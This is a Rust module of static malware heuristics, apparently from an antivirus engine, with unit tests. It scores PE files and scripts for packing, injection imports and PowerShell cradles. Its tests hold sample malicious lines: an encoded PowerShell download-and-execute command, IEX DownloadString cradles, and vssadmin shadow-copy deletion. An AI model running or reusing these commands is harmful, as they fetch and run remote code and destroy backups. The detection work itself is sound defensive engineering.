//! Static heuristics for PE executables and scripts. Every indicator carries an explanation;
//! indicators are combined with a noisy-OR so independent weak signals add up without exceeding 1.0.

use crate::hash::entropy;
use crate::verdict::{DetectionMethod, Finding, Severity};

/// Minimum combined score before a heuristic finding is reported.
pub const REPORT_THRESHOLD: f32 = 0.6;
const SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const SCN_MEM_WRITE: u32 = 0x8000_0000;
const PACKER_SECTIONS: &[&str] = &[
    "upx0", "upx1", "upx2", ".aspack", ".adata", ".mpress1", ".mpress2", ".themida", ".vmp0",
    ".vmp1", ".petite", ".nsp0", ".nsp1",
];

#[derive(Debug, Clone, PartialEq)]
pub struct Indicator {
    pub weight: f32,
    pub reason: String,
}

pub fn combine(indicators: &[Indicator]) -> f32 {
    1.0 - indicators
        .iter()
        .fold(1.0f32, |acc, i| acc * (1.0 - i.weight.clamp(0.0, 1.0)))
}

fn to_finding(kind: &str, indicators: Vec<Indicator>) -> Option<Finding> {
    let score = combine(&indicators);
    if score < REPORT_THRESHOLD {
        return None;
    }
    let reasons: Vec<String> = indicators
        .iter()
        .map(|i| format!("{} (+{:.2})", i.reason, i.weight))
        .collect();
    Some(Finding {
        method: DetectionMethod::Heuristic,
        threat_name: format!("Heuristic.{kind}.Suspicious"),
        family: None,
        severity: if score >= 0.85 {
            Severity::High
        } else {
            Severity::Medium
        },
        confidence: (score * 100.0).round() / 100.0,
        explanation: format!(
            "Combined heuristic score {:.2} from: {}",
            score,
            reasons.join("; ")
        ),
    })
}

pub fn is_pe(data: &[u8]) -> bool {
    data.len() >= 0x40 && &data[..2] == b"MZ"
}

/// Import-name indicators (process injection / credential access / anti-analysis).
pub fn import_indicators(imports: &[String]) -> Vec<Indicator> {
    let has = |n: &str| imports.iter().any(|i| i.eq_ignore_ascii_case(n));
    let mut out = Vec::new();
    let remote_alloc = has("VirtualAllocEx") || has("NtAllocateVirtualMemory");
    let remote_write = has("WriteProcessMemory") || has("NtWriteVirtualMemory");
    let remote_exec = has("CreateRemoteThread")
        || has("NtCreateThreadEx")
        || has("QueueUserAPC")
        || has("RtlCreateUserThread");
    if remote_alloc && remote_write && remote_exec {
        out.push(Indicator { weight: 0.45, reason: "imports the classic remote process injection sequence (allocate, write, execute in another process)".into() });
    }
    if (has("SetWindowsHookExA") || has("SetWindowsHookExW"))
        && (has("GetAsyncKeyState") || has("GetKeyboardState"))
    {
        out.push(Indicator {
            weight: 0.3,
            reason: "imports global keyboard hook and key-state APIs (keylogger pattern)".into(),
        });
    }
    if has("MiniDumpWriteDump") && (has("OpenProcess") || has("NtOpenProcess")) {
        out.push(Indicator {
            weight: 0.3,
            reason: "can open other processes and write memory dumps (credential dumping pattern)"
                .into(),
        });
    }
    if has("IsDebuggerPresent")
        && has("CheckRemoteDebuggerPresent")
        && has("NtQueryInformationProcess")
    {
        out.push(Indicator {
            weight: 0.1,
            reason: "multiple anti-debugging checks".into(),
        });
    }
    out
}

pub fn analyse_pe(data: &[u8]) -> Option<Finding> {
    let pe = goblin::pe::PE::parse(data).ok()?;
    let mut ind = Vec::new();
    let mut entry_section_found = false;
    let mut entry_in_writable = false;
    for s in &pe.sections {
        let name = s.name().unwrap_or("").to_ascii_lowercase();
        let exec = s.characteristics & SCN_MEM_EXECUTE != 0;
        let write = s.characteristics & SCN_MEM_WRITE != 0;
        let start = s.pointer_to_raw_data as usize;
        let end = start
            .saturating_add(s.size_of_raw_data as usize)
            .min(data.len());
        let raw = if start < end {
            &data[start..end]
        } else {
            &[][..]
        };
        if PACKER_SECTIONS.contains(&name.as_str()) {
            ind.push(Indicator {
                weight: 0.35,
                reason: format!("section '{name}' is typical of an executable packer/protector"),
            });
        }
        if exec && write {
            ind.push(Indicator {
                weight: 0.3,
                reason: format!("section '{name}' is both writable and executable"),
            });
        }
        if exec && raw.len() >= 1024 {
            let e = entropy(raw);
            if e > 7.2 {
                ind.push(Indicator { weight: 0.35, reason: format!("executable section '{name}' has very high entropy ({e:.2} bits/byte), suggesting packed or encrypted code") });
            }
        }
        let va = s.virtual_address as usize;
        let vsize = (s.virtual_size.max(s.size_of_raw_data)) as usize;
        let entry = pe.entry as usize;
        if entry >= va && entry < va + vsize {
            entry_section_found = true;
            entry_in_writable = write;
        }
    }
    if !pe.sections.is_empty() && !entry_section_found && pe.entry != 0 {
        ind.push(Indicator {
            weight: 0.3,
            reason: "entry point lies outside every section".into(),
        });
    } else if entry_in_writable {
        ind.push(Indicator {
            weight: 0.2,
            reason: "entry point is in a writable section".into(),
        });
    }
    let imports: Vec<String> = pe.imports.iter().map(|i| i.name.to_string()).collect();
    if !pe.sections.is_empty() && imports.len() < 3 && !pe.is_lib {
        ind.push(Indicator { weight: 0.15, reason: format!("unusually small import table ({} imports), common when imports are resolved at runtime by packers", imports.len()) });
    }
    ind.extend(import_indicators(&imports));
    to_finding("PE", ind)
}

fn longest_b64_run(s: &[u8]) -> usize {
    let mut best = 0;
    let mut cur = 0;
    for &b in s {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn b64_run_after(text: &str, marker: &str) -> usize {
    let mut best = 0;
    let mut from = 0;
    while let Some(pos) = text[from..].find(marker) {
        let start = from + pos + marker.len();
        let rest = text[start..].trim_start_matches([' ', '\t', '"', '\'']);
        best = best.max(longest_b64_run(
            rest.split_whitespace().next().unwrap_or("").as_bytes(),
        ));
        from = start;
    }
    best
}

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "hta", "bat", "cmd", "sh",
];

pub fn looks_like_script(path_ext: Option<&str>) -> bool {
    path_ext
        .map(|e| SCRIPT_EXTS.contains(&e.to_ascii_lowercase().as_str()))
        .unwrap_or(false)
}

pub fn script_indicators(data: &[u8]) -> Vec<Indicator> {
    let slice = &data[..data.len().min(4 << 20)];
    let text = String::from_utf8_lossy(slice).to_ascii_lowercase();
    let has = |n: &str| text.contains(n);
    let mut ind = Vec::new();
    let enc = [" -enc ", " -encodedcommand ", " -ec ", " -e "]
        .iter()
        .map(|m| b64_run_after(&text, m))
        .max()
        .unwrap_or(0);
    if enc >= 100 {
        ind.push(Indicator {
            weight: 0.45,
            reason: format!("PowerShell runs a {enc}-character encoded command"),
        });
    }
    let exec = has("iex") || has("invoke-expression");
    let dl = has("downloadstring")
        || has("downloadfile")
        || has("invoke-webrequest")
        || has("net.webclient")
        || has("start-bitstransfer");
    if exec && dl {
        ind.push(Indicator {
            weight: 0.55,
            reason:
                "downloads content from the network and executes it in memory (download cradle)"
                    .into(),
        });
    }
    if has("frombase64string") {
        ind.push(Indicator {
            weight: 0.2,
            reason: "decodes Base64 data at runtime".into(),
        });
    }
    if has("-windowstyle hidden") || has("-w hidden") {
        ind.push(Indicator {
            weight: 0.2,
            reason: "hides its window".into(),
        });
    }
    if has("-executionpolicy bypass") || has("-ep bypass") || has("-exec bypass") {
        ind.push(Indicator {
            weight: 0.15,
            reason: "bypasses the PowerShell execution policy".into(),
        });
    }
    if has("certutil") && (has("-urlcache") || has("-decode")) {
        ind.push(Indicator {
            weight: 0.4,
            reason: "uses certutil to download or decode files (living-off-the-land technique)"
                .into(),
        });
    }
    if (has("mshta") && has("http"))
        || (has("regsvr32") && has("/i:http"))
        || has("rundll32 javascript:")
    {
        ind.push(Indicator {
            weight: 0.5,
            reason:
                "uses a signed Windows binary to run remote script content (LOLBin proxy execution)"
                    .into(),
        });
    }
    if has("wscript.shell") && has(".run") {
        ind.push(Indicator {
            weight: 0.15,
            reason: "launches commands through WScript.Shell".into(),
        });
    }
    if text.matches("fromcharcode").count() >= 10 || text.matches("chr(").count() >= 20 {
        ind.push(Indicator {
            weight: 0.3,
            reason: "builds strings from character codes (obfuscation)".into(),
        });
    }
    if longest_b64_run(text.as_bytes()) >= 2000 {
        ind.push(Indicator {
            weight: 0.2,
            reason: "contains a very large Base64 blob (embedded payload)".into(),
        });
    }
    if (has("vssadmin") && has("delete") && has("shadows"))
        || (has("wmic") && has("shadowcopy") && has("delete"))
        || (has("wbadmin") && has("delete") && has("catalog"))
        || (has("bcdedit") && has("recoveryenabled") && has("no"))
    {
        ind.push(Indicator { weight: 0.6, reason: "deletes shadow copies, backup catalogs or disables recovery (ransomware preparation)".into() });
    }
    ind
}

pub fn analyse_script(data: &[u8]) -> Option<Finding> {
    to_finding("Script", script_indicators(data))
}

#[cfg(test)]
pub(crate) mod testpe {
    /// Builds a minimal, valid PE32+ image with the given sections: (name, characteristics, raw data).
    pub fn build(sections: &[(&str, u32, Vec<u8>)], entry_rva: u32) -> Vec<u8> {
        let mut out = vec![0u8; 0x200];
        out[0..2].copy_from_slice(b"MZ");
        out[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        let mut h = Vec::new();
        h.extend_from_slice(b"PE\0\0");
        h.extend_from_slice(&0x8664u16.to_le_bytes());
        h.extend_from_slice(&(sections.len() as u16).to_le_bytes());
        h.extend_from_slice(&[0u8; 12]);
        h.extend_from_slice(&240u16.to_le_bytes());
        h.extend_from_slice(&0x22u16.to_le_bytes());
        let size_of_image = 0x1000 + 0x1000 * sections.len() as u32;
        let mut opt = Vec::new();
        opt.extend_from_slice(&0x20bu16.to_le_bytes());
        opt.extend_from_slice(&[14, 0]);
        opt.extend_from_slice(&[0u8; 12]);
        opt.extend_from_slice(&entry_rva.to_le_bytes());
        opt.extend_from_slice(&0x1000u32.to_le_bytes());
        opt.extend_from_slice(&0x1_4000_0000u64.to_le_bytes());
        opt.extend_from_slice(&0x1000u32.to_le_bytes());
        opt.extend_from_slice(&0x200u32.to_le_bytes());
        opt.extend_from_slice(&[6, 0, 0, 0, 0, 0, 0, 0, 6, 0, 0, 0, 0, 0, 0, 0]);
        opt.extend_from_slice(&size_of_image.to_le_bytes());
        opt.extend_from_slice(&0x200u32.to_le_bytes());
        opt.extend_from_slice(&0u32.to_le_bytes());
        opt.extend_from_slice(&3u16.to_le_bytes());
        opt.extend_from_slice(&0x8160u16.to_le_bytes());
        for v in [0x100000u64, 0x1000, 0x100000, 0x1000] {
            opt.extend_from_slice(&v.to_le_bytes());
        }
        opt.extend_from_slice(&0u32.to_le_bytes());
        opt.extend_from_slice(&16u32.to_le_bytes());
        opt.extend_from_slice(&[0u8; 128]);
        assert_eq!(opt.len(), 240);
        h.extend_from_slice(&opt);
        let mut raw_ptr = 0x200u32;
        let mut bodies = Vec::new();
        for (i, (name, ch, data)) in sections.iter().enumerate() {
            let mut n = [0u8; 8];
            n[..name.len()].copy_from_slice(name.as_bytes());
            let raw_size = (data.len() as u32).div_ceil(0x200) * 0x200;
            h.extend_from_slice(&n);
            h.extend_from_slice(&(data.len() as u32).to_le_bytes());
            h.extend_from_slice(&(0x1000 + 0x1000 * i as u32).to_le_bytes());
            h.extend_from_slice(&raw_size.to_le_bytes());
            h.extend_from_slice(&raw_ptr.to_le_bytes());
            h.extend_from_slice(&[0u8; 12]);
            h.extend_from_slice(&ch.to_le_bytes());
            let mut body = data.clone();
            body.resize(raw_size as usize, 0);
            bodies.push(body);
            raw_ptr += raw_size;
        }
        out[0x40..0x40 + h.len()].copy_from_slice(&h);
        for b in bodies {
            out.extend_from_slice(&b);
        }
        out
    }

    pub fn pseudo_random(n: usize, seed: u64) -> Vec<u8> {
        let mut x = seed;
        (0..n)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 7;
                x ^= x << 17;
                (x >> 24) as u8
            })
            .collect()
    }
}

#[cfg(test)]
mod tests {
    use super::testpe::*;
    use super::*;

    const CODE: u32 = 0x6000_0020; // CNT_CODE | MEM_EXECUTE | MEM_READ
    const RW: u32 = 0xC000_0040; // INITIALIZED_DATA | READ | WRITE

    fn ordinary_code() -> Vec<u8> {
        // low-entropy, code-like bytes
        (0..4096u32)
            .map(|i| {
                [
                    0x48, 0x89, 0x5c, 0x24, 0x08, 0x57, 0x48, 0x83, 0xec, 0x20, 0xc3, 0x90,
                ][(i % 12) as usize]
            })
            .collect()
    }

    #[test]
    fn benign_pe_not_flagged() {
        let pe = build(
            &[
                (".text", CODE, ordinary_code()),
                (".data", RW, vec![1; 512]),
            ],
            0x1000,
        );
        assert!(goblin::pe::PE::parse(&pe).is_ok());
        // only the "small import table" indicator applies (0.15) → far below the threshold
        assert!(analyse_pe(&pe).is_none());
    }

    #[test]
    fn packed_pe_flagged_with_explanation() {
        let packed = pseudo_random(8192, 42);
        let pe = build(
            &[
                ("UPX0", CODE | RW, vec![0; 512]),
                ("UPX1", CODE | RW, packed),
            ],
            0x2000,
        );
        let f = analyse_pe(&pe).expect("should be suspicious");
        assert_eq!(f.method, DetectionMethod::Heuristic);
        assert!(f.confidence >= 0.85, "{}", f.confidence);
        assert!(
            f.explanation.contains("packer")
                && f.explanation.contains("entropy")
                && f.explanation.contains("writable and executable")
        );
        // heuristics stay "suspicious" below 0.95 so they are never auto-quarantined as certain malware
        assert_eq!(f.verdict(), crate::Verdict::Suspicious);
    }

    #[test]
    fn injection_imports() {
        let imps: Vec<String> = ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        assert_eq!(import_indicators(&imps).len(), 1);
        let benign: Vec<String> = ["CreateFileW", "ReadFile", "CloseHandle"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        assert!(import_indicators(&benign).is_empty());
    }

    #[test]
    fn malicious_powershell_flagged() {
        let blob = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGkAbgB2AGEAbABpAGQALwBwACcAKQA=";
        let s = format!("powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -Enc {blob}\n");
        let f = analyse_script(s.as_bytes()).expect("flag");
        assert!(f.explanation.contains("encoded command"));
        let cradle =
            b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')";
        assert!(
            script_indicators(cradle)
                .iter()
                .any(|i| i.reason.contains("download cradle"))
        );
        let hidden_cradle = b"powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\"";
        assert!(analyse_script(hidden_cradle).is_some());
    }

    #[test]
    fn ransomware_prep_flagged() {
        let s = b"@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No\r\n";
        let f = analyse_script(s).expect("flag");
        assert!(f.explanation.contains("shadow copies"));
    }

    #[test]
    fn ordinary_admin_script_not_flagged() {
        let s = b"$files = Get-ChildItem C:\\Logs -Filter *.log\nforeach ($f in $files) { Compress-Archive $f.FullName \"$($f.FullName).zip\" }\nWrite-Host 'done'\n";
        assert!(analyse_script(s).is_none());
        let s2 = b"Invoke-WebRequest https://example.com/file.zip -OutFile file.zip\n";
        assert!(analyse_script(s2).is_none());
    }
}
